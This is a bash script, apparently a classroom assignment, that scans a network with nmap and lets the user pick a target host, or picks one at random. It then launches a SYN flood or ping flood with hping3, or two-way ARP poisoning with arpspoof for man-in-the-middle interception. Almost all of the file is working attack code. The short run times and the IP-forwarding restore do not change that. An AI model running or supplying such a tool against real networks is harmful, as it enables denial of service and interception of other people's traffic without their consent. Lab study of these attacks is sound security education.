#!/bin/bash

#The script will first check if the user is root and has "admin privileges"
root_check(){
    if [[ ! $(id -u) == "0" ]];
        then
            echo "The tool must run as root."
            exit 1
    fi
}

hello(){
    figlet "Welcome!"
}

#The script will create a report folder + timestamp of the start of the script
reporting(){
original_ip_forward="$(sysctl -n net.ipv4.ip_forward)"
ts=$(date "+%H:%M")
ts2=$(date "+%I:%M %p")
mkdir -p ./reports_$ts 2> /dev/null
#echo "The tool will save output logs and reports at: $(pwd)/reports_$ts"
echo "The tool has started at: $ts2" >> "./reports_$ts/report"
}

#The script will ask the user to input a network range and make sure that its valid + will scan the network for list hosts
validate_and_scan(){
    read -p "Please enter your target network range [ip/netmask-10.0.0.0/24]: " network_ip
    ip="$(echo $network_ip | cut -d "/" -f 1)"
    netmask="$(echo $network_ip | cut -d "/" -f 2)"

    if [[ ! $ip =~ ^([0-9]{1,3}\.){3}[0-9]{1,3}$ ]];
        then
            echo "Your IP address is invalid, Please try again.."
            sleep 1
            validate_and_scan
            return
    fi
    if [[ ! $netmask -lt 32 ]];
        then
            echo "Your netmask is invalid, Please try again.."
            sleep 1
            validate_and_scan
            return
        else
            echo "The tool is scanning the network: $network_ip, Please wait..." | tee -a "./reports_$ts/report"
    fi

    nmap -Pn -sV --exclude 192.168.202.128 --open -T5 $network_ip -oN "./reports_$ts/nmap_scan" &> /dev/null
    awk '/Nmap scan report for/ {ip=$NF; sub(/[()]/, "", ip)} /Host is up/ {print "\n[" ++i "] Host: " ip} /^[0-9]+\/tcp[[:space:]]+open/ {print "    - Port: " $1 " (" $3 ")"}' "./reports_$ts/nmap_scan" &> "./reports_$ts/hosts"
}

#The script will pick a host randomly if the user chooses so
host_select(){
    echo "The tool has found the following hosts:"
    cat "./reports_$ts/hosts" | grep Host
    echo "--------------------------------------------------"
    read -p "Please select your target host by number [press 'Enter' for random]:" host_selected
    target_ip=$(awk -v num="[$host_selected]" '$1 == num {print $3}' "./reports_$ts/hosts")
    if [[ -n "$target_ip" ]];
    then
        echo "You have selected the host: $target_ip" | tee -a "./reports_$ts/report"
    else
        target_ip=$(awk 'BEGIN{srand()} $1 ~ /^\[[0-9]+\]$/ {c++; if (rand() < 1/c) ip=$3} END{print ip}' "./reports_$ts/hosts")
        [[ -n "$target_ip" ]] && echo "The tool has selected the host: $target_ip" | tee -a "./reports_$ts/report"
    fi
}

#The tool will ask the user to choose an attack or the tool will choose randomly
attack_choice(){
echo "--------------------------------------------------"
read -p "=== Attacks ===

[1] SYN Flood (DoS):
  • Flood the target by sending fake connection requests

[2] ARP Poisoning (MITM):
  • Send fake ARP replies to link to a legitimate IP address

[3] Ping Flood (DoS):
  • Flood the target by sending ICMP packets
===========================================================
[*] Please choose an attack [1/2/3] [press 'Enter' for random]:" attack_chosen

if [[ -z $attack_chosen ]];
    then
        attack_chosen=$(( RANDOM % 3 + 1 ))
fi

case $attack_chosen in
    1)
        echo "You have chosen the SYN Flood Attack" | tee -a "./reports_$ts/report"
        ;;
    2)
        echo "You have chosen the ARP Poisoning Attack" | tee -a "./reports_$ts/report"
        ;;
    3)
        echo "You have chosen the Ping Flood Attack" | tee -a "./reports_$ts/report"
        ;;
    *)
        echo "Invalid input..."
        attack_choice
        return
        ;;
esac
}

attacks(){
    case $attack_chosen in
        1)
            #The tool will send SYN requests using hping3
            echo "--------------------------------------------------"
            echo "Starting SYN Flood Attack against $target_ip..."
            {
                echo "=== Attack Log ==="
                echo "Attack Type : SYN Flood"
                echo "Time Ran    : $(date '+%Y-%m-%d %H:%M:%S')"
                echo "Target IP   : $target_ip"
                echo "-------------------"
                timeout 10s hping3 -S --rand-source -i u100 -c 50000 -p 80 $target_ip 2>&1
            } > "/var/log/syn.log"
            echo "Attack has finished, Logs are saved at /var/log/syn.log"
            echo "--------------------------------------------------"
        ;;
        2)
            #The tool will send ARP replys using arpspoof
            echo "--------------------------------------------------"
            echo "Starting ARP Poisoning Attack against $target_ip..."
            sysctl -w net.ipv4.ip_forward=1 >/dev/null 2>&1
            interface="$(ip route show default | awk '/default/ {print $5; exit}')"
            dg_ip="$(ip route show default | awk '/default/ {print $3; exit}')"
            {
                echo "=== Attack Log ==="
                echo "Attack Type : ARP Poisoning"
                echo "Time Ran    : $(date '+%Y-%m-%d %H:%M:%S')"
                echo "Target IP   : $target_ip"
                echo "-------------------"
            } > /var/log/arp.log

            arpspoof -i "$interface" -t "$target_ip" "$dg_ip" >> /var/log/arp.log 2>&1 &
            pid1=$!
            arpspoof -i "$interface" -t "$dg_ip" "$target_ip" >> /var/log/arp.log 2>&1 &
            pid2=$!
            sleep 5
            kill "$pid1" "$pid2" 2>/dev/null || true
            wait "$pid1" "$pid2" 2>/dev/null || true

            echo "Attack has finished, Logs are saved at /var/log/arp.log"
            echo "--------------------------------------------------"
        ;;
        3)
            #The tool will send ICMP packets using hping3
            echo "--------------------------------------------------"
            echo "Starting Ping Flood Attack against $target_ip..."
            {
                echo "=== Attack Log ==="
                echo "Attack Type : Ping Flood"
                echo "Time Ran    : $(date '+%Y-%m-%d %H:%M:%S')"
                echo "Target IP   : $target_ip"
                echo "-------------------"
                timeout 10s hping3 --icmp -c 500 $target_ip 2>&1
            } > "/var/log/ping.log"
            echo "Attack has finished, Logs are saved at /var/log/ping.log"
            echo "--------------------------------------------------"
        ;;
    esac
}

#For the creativity part The tool will restore and disable IP forwarding when ARP Poisoning attack was executed
restore_ip_forward(){
    sysctl -w "net.ipv4.ip_forward=$original_ip_forward" >/dev/null
}

#If the user wants, The tool will show the full log file on the selected attack
summary(){
    case $attack_chosen in
    1)
        cat /var/log/syn.log 2>/dev/null
    ;;
    2)
        cat /var/log/arp.log 2>/dev/null
    ;;
    3)
        cat /var/log/ping.log 2>/dev/null
    ;;
    esac
}

#For the additional creativity part I have used a query to let the user pick to view the log file or not
log_analysis(){
    read -p "Would you like to view the created log file? [y/n]:" la
    if [[ $la == "y" ]];
        then
            echo "--------------------------------------------------"
            summary
        else
            :
    fi
}

root_check
hello
reporting
validate_and_scan
host_select
attack_choice
attacks
restore_ip_forward
log_analysis
